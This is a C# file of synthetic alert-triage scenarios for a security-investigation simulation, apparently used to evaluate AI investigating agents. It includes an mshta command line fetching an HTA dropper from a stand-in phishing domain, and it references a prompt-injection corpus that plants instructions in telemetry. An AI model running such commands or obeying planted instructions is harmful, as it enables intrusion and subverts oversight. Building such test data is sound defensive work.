using Vigil.Contracts.Telemetry;

namespace Vigil.Simulation.Scenarios;

/// <summary>
/// Benign (false positive): an IT administrator's signed maintenance script, started by the SCCM agent, talks to the
/// corporate update mirror. Looks like the true positive at first glance (encoded PowerShell, outbound HTTPS).
/// </summary>
public static class BenignAdminScriptScenario
{
    public const string Name = "benign-admin-script";
    public const string Host = "WS-ADMIN-3";
    public const string User = "it.admin";
    public const string UpdateMirror = "192.0.2.80";

    public const string Alert =
        "EDR: powershell.exe with an encoded command on WS-ADMIN-3 (user it.admin); outbound HTTPS to 192.0.2.80.";

    private static readonly DateTimeOffset Start = new(2026, 12, 1, 2, 0, 0, TimeSpan.Zero);

    public static Scenario Create() => new(
        Name,
        Alert,
        Classifications.FalsePositive,
        AuthEvents: [new AuthEvent("ev-auth-101", Start, Host, User, "success", "10.0.0.5")],
        ProcessEvents:
        [
            new ProcessEvent("ev-proc-101", Start.AddMinutes(1), Host, "SYSTEM", "ccmexec.exe", "ccmexec.exe", "services.exe"),
            new ProcessEvent("ev-proc-102", Start.AddMinutes(2), Host, User, "powershell.exe",
                "powershell.exe -ExecutionPolicy AllSigned -EncodedCommand UwB0AGEAcgB0AC0ATQBhAGkAbgB0AGUAbgBhAG4AYwBlAA== (signed: Contoso IT Code Signing)",
                "ccmexec.exe"),
        ],
        NetworkConnections:
        [
            new NetworkConnection("ev-net-101", Start.AddMinutes(2).AddSeconds(5), Host, "powershell.exe", UpdateMirror, 443, 52_311, "updates.contoso.example"),
        ],
        Indicators:
        [
            new IndicatorReport("ev-intel-101", UpdateMirror, "ipv4", "benign", ["corporate-update-mirror"], "2025-03-01", "synthetic-intel"),
        ],
        PassiveDns: [new PassiveDnsRecord("ev-pdns-101", UpdateMirror, ["updates.contoso.example"])],
        Assets:
        [
            new Asset("ev-asset-101", Host, "host", User, "medium", "Admin workstation managed by SCCM; scripts must be signed by Contoso IT Code Signing."),
            new Asset("ev-asset-102", User, "user", "IT Operations", "medium", "IT administrator; runs the monthly maintenance window 02:00-04:00 UTC."),
        ],
        ThreatContexts: []);
}

/// <summary>
/// Contradictory evidence: the endpoint shows a vendor-signed updater, while threat intelligence rates the destination
/// IP malicious. The network data resolves it: the IP is shared hosting and the updater talked to the vendor's own
/// domain, not to the co-hosted botnet domain.
/// </summary>
public static class ContradictorySignalsScenario
{
    public const string Name = "contradictory-signals";
    public const string Host = "LAPTOP-12";
    public const string User = "m.kowalski";
    public const string SharedIp = "198.51.100.77";

    public const string Alert =
        "NDR: LAPTOP-12 (user m.kowalski) connected to 198.51.100.77, an IP on a threat-intelligence block list.";

    private static readonly DateTimeOffset Start = new(2026, 12, 2, 10, 15, 0, TimeSpan.Zero);

    public static Scenario Create() => new(
        Name,
        Alert,
        Classifications.FalsePositive,
        AuthEvents: [new AuthEvent("ev-auth-201", Start, Host, User, "success", "10.0.4.12")],
        ProcessEvents:
        [
            new ProcessEvent("ev-proc-201", Start.AddMinutes(1), Host, "SYSTEM", "AcmeUpdater.exe",
                "\"C:\\Program Files\\Acme\\AcmeUpdater.exe\" /check (signed: Acme Software Ltd)", "services.exe"),
        ],
        NetworkConnections:
        [
            new NetworkConnection("ev-net-201", Start.AddMinutes(1).AddSeconds(2), Host, "AcmeUpdater.exe", SharedIp, 443, 4_096, "updates.acme-software.example"),
        ],
        Indicators:
        [
            new IndicatorReport("ev-intel-201", SharedIp, "ipv4", "malicious", ["c2", "shared-hosting"], "2026-09-14", "synthetic-intel"),
        ],
        PassiveDns: [new PassiveDnsRecord("ev-pdns-201", SharedIp, ["updates.acme-software.example", "cdn-bad.example"])],
        Assets:
        [
            new Asset("ev-asset-201", Host, "host", User, "low", "Windows 11 laptop; Acme Office Suite installed by IT; EDR in block mode."),
        ],
        ThreatContexts:
        [
            new ThreatContext("ev-tctx-201", SharedIp, "Commodity botnet on shared hosting", ["T1071.001"],
                "Shared hosting IP: cdn-bad.example is botnet command-and-control; updates.acme-software.example is the vendor's legitimate update service."),
        ]);
}

/// <summary>
/// Insufficient intel: the destination IP is unknown to threat intelligence. Only enrichment (passive DNS, then threat
/// context on the domain) reveals a credential-phishing kit, so the first threat-intel pass is inconclusive.
/// </summary>
public static class InsufficientIntelScenario
{
    public const string Name = "insufficient-intel";
    public const string Host = "LAPTOP-21";
    public const string User = "a.nowak";
    public const string UnknownIp = "203.0.113.99";
    public const string PhishingDomain = "login-sso-portal.example";

    public const string Alert =
        "EDR: outlook.exe spawned mshta.exe on LAPTOP-21 (user a.nowak); outbound HTTPS to 203.0.113.99.";

    private static readonly DateTimeOffset Start = new(2026, 12, 2, 14, 40, 0, TimeSpan.Zero);

    public static Scenario Create() => new(
        Name,
        Alert,
        Classifications.TruePositive,
        AuthEvents: [new AuthEvent("ev-auth-301", Start, Host, User, "success", "10.0.6.31")],
        ProcessEvents:
        [
            new ProcessEvent("ev-proc-301", Start.AddMinutes(1), Host, User, "mshta.exe",
                "mshta.exe https://login-sso-portal.example/s.hta", "outlook.exe"),
        ],
        NetworkConnections:
        [
            new NetworkConnection("ev-net-301", Start.AddMinutes(1).AddSeconds(3), Host, "mshta.exe", UnknownIp, 443, 91_204, PhishingDomain),
        ],
        Indicators: [],
        PassiveDns: [new PassiveDnsRecord("ev-pdns-301", UnknownIp, [PhishingDomain])],
        Assets:
        [
            new Asset("ev-asset-301", Host, "host", User, "medium", "Windows 11 laptop; EDR in detect-only mode."),
            new Asset("ev-asset-302", User, "user", "Sales", "medium", "Sales manager; mailbox targeted by phishing twice in 2026."),
        ],
        ThreatContexts:
        [
            new ThreatContext("ev-tctx-301", PhishingDomain, "SSO credential-phishing kit", ["T1566.002", "T1218.005"],
                "Domain registered 2026-11-30; hosts an HTA dropper and a fake SSO page harvesting credentials."),
        ]);
}

/// <summary>All built-in scenarios.</summary>
public static class AllScenarios
{
    /// <summary>The investigation variants: true positive, benign, contradictory evidence, insufficient intel.</summary>
    public static IReadOnlyList<Scenario> Variants() =>
    [
        SuspiciousLaptopScenario.Create(),
        BenignAdminScriptScenario.Create(),
        ContradictorySignalsScenario.Create(),
        InsufficientIntelScenario.Create(),
    ];

    /// <summary>
    /// The prompt-injection corpus: planted instructions in telemetry, intel and asset data, and an instruction only one
    /// sub-agent can read, which must not be relayed.
    /// </summary>
    public static IReadOnlyList<Scenario> Injections() =>
        [InjectedTruePositiveScenario.Create(), InjectedBenignScenario.Create(), RelayedInjectionScenario.Create()];

    /// <summary>The clean twin of every injection scenario: the same data without the planted instructions (evals).</summary>
    public static IReadOnlyList<Scenario> CleanTwins() =>
        [InjectedTruePositiveScenario.CreateClean(), InjectedBenignScenario.CreateClean(), RelayedInjectionScenario.CreateClean()];

    /// <summary>The scenarios the product offers: the variants and the injection corpus.</summary>
    public static IReadOnlyList<Scenario> Create() => [.. Variants(), .. Injections()];

    /// <summary>Every scenario the data source serves: <see cref="Create"/> and the clean twins.</summary>
    public static IReadOnlyList<Scenario> All() => [.. Create(), .. CleanTwins()];
}
